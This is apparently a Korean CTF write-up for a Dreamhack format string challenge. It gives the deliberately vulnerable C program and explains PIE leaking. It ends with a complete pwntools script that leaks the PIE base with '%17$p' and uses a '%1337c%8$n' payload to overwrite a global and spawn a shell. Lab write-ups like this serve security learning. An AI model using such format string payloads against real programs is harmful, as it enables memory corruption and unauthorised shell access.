### 🍞 개념

---

#### 👉 x86-64 함수 호출 규약

#### 👉 PIE leak

#### 👉 bss 영역

### 🔎 코드 분석

---

```c
// Name: fsb_overwrite.c
// Compile: gcc -o fsb_overwrite fsb_overwrite.c

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void get_string(char *buf, size_t size) {
  ssize_t i = read(0, buf, size);
  if (i == -1) {
    perror("read");
    exit(1);
  }
  if (i < size) {
    if (i > 0 && buf[i - 1] == '\n') i--;
    buf[i] = 0;
  }
}

int changeme;

int main() {
  char buf[0x20];
  
  setbuf(stdout, NULL);
  
  while (1) {
    get_string(buf, 0x20);
    printf(buf);
    puts("");
    if (changeme == 1337) {
      system("/bin/sh");
    }
  }
}

```

```c
void get_string(char *buf, size_t size) {
  ssize_t i = read(0, buf, size);
  if (i == -1) {
    perror("read");
    exit(1);
  }
  if (i < size) {
    if (i > 0 && buf[i - 1] == '\n') i--;
    buf[i] = 0;
  }
}
```

개행 글자를 널 문자열로 만들어주는 함수 존재

```c
int changeme;

int main() {
  char buf[0x20];
  
  setbuf(stdout, NULL);
  
  while (1) {
    get_string(buf, 0x20);
    printf(buf);
    puts("");
    if (changeme == 1337) {
      system("/bin/sh");
    }
  }
}
```

별다른 특별한 함수는 없고, 전역에 있는 changeme가 1337이 되도록 조작할 수 있으면 셸 탈취가 가능

<img width="512" height="380" alt="image" src="https://github.com/user-attachments/assets/1be4ffcb-1c15-48c5-aab9-acd7f735cc4b" />

Full RELRO이기 때문에 GOT Overwrite는 불가능

`changeme`는 전역변수이므로 쓰기 가능한 영역에 위치해있을 것

그러나 PIE가 활성화되어있기 때문에, 전역 변수인 `changeme`의 주소는 실행마다 바뀜

PIE 베이스를 leak하는 것이 필요함

### 🗡️ 익스플로잇

---

x86-64 아키텍처에서는 함수 호출시 `rdi`, `rsi`, `rdx`, `r8`, `r9` 사용 이후에 스택을 사용해서 인자를 넘긴다

우리가 알고싶은 것은 스택에 있는 버퍼와 스택에 존재하는 메인함수 리턴 주소 등등이 알고싶기 때문에, `printf`로 유출 시 1, 2, 3, 4, 5번 인자 값은 유출하지 않아도 된다

<img width="1126" height="130" alt="image" src="https://github.com/user-attachments/assets/67b5fbac-3cf7-4fa8-842f-9bc9207a210c" />

6번 인덱스에 버퍼가 위치하는 것을 확인 가능

<img width="1050" height="134" alt="image" src="https://github.com/user-attachments/assets/c54820c6-2c29-4432-9e13-760925771984" />

17번 인덱스에 0x55..로 시작하는 PIE 주소 확인 가능

0x555555555293 에서 현재 base 주소를 빼면 오프셋 구하기가 가능

<img width="1608" height="1190" alt="image" src="https://github.com/user-attachments/assets/66509798-78e5-4735-b5d6-5d1fe6b2bb02" />

현재 PIE는 0x555555554000에 로드되었으므로 오프셋은 0x1293 임을 확인 가능

#### 1️⃣ PIE 베이스 leak

```python
p.sendline(b'%17$p')
leak = int(p.recvline().strip(), 16)
```

#### 2️⃣ PIE 베이스 역산

```python
elf.address = leak - 0x1293
changeme = elf.symbols['changeme']
```

`elf.address`에 PIE base값을 저장하면 이후 자동 계산

#### 3️⃣ payload 전송

```python
payload = b'%1337c%8$n'.ljust(16, b'A') + p64(changeme)
p.sendline(payload)
```

6번째 위치에 버퍼가 존재하는 것을 확인

`%1337c%8$n`이 8바이트를 넘어가기 때문에, 16바이트로 정렬시켜 6, 7번째 인덱스를 채우고 8번째 인덱스에 changeme의 주소값을 넣어서 해당 위치에 1337을 작성할 수 있게 함

**❓`p64(changeme)%1337c%6$n` 으로 하면 안되는 이유**

`changeme`의 주소에 널바이트가 포함되어 있기 때문에 `printf`가 전부 다 읽어오지 못 함

```python
from pwn import *

p = remote('host3.dreamhack.games', 14003)
elf = ELF('./fsb_overwrite')

p.sendline(b'%17$p')
leak = int(p.recvline().strip(), 16)

elf.address = leak - 0x1293
changeme = elf.symbols['changeme']

payload = b'%1337c%8$n'.ljust(16, b'A') + p64(changeme)
p.sendline(payload)

p.interactive()
```

로컬에선 17번째가 맞는데, 원격에서 안 됨

<img width="1259" height="952" alt="image" src="https://github.com/user-attachments/assets/3ce95b76-9d72-4e2d-9107-935200bff6b0" />

원격에서는 `0x55607c917293`이 **15번째**에 있는 것을 확인 가능

하위 3자리가 0x293으로 완전히 동일하기 때문에, 로컬에서 확인했던 PIE 포인터랑 완전히 동일한 포인터임
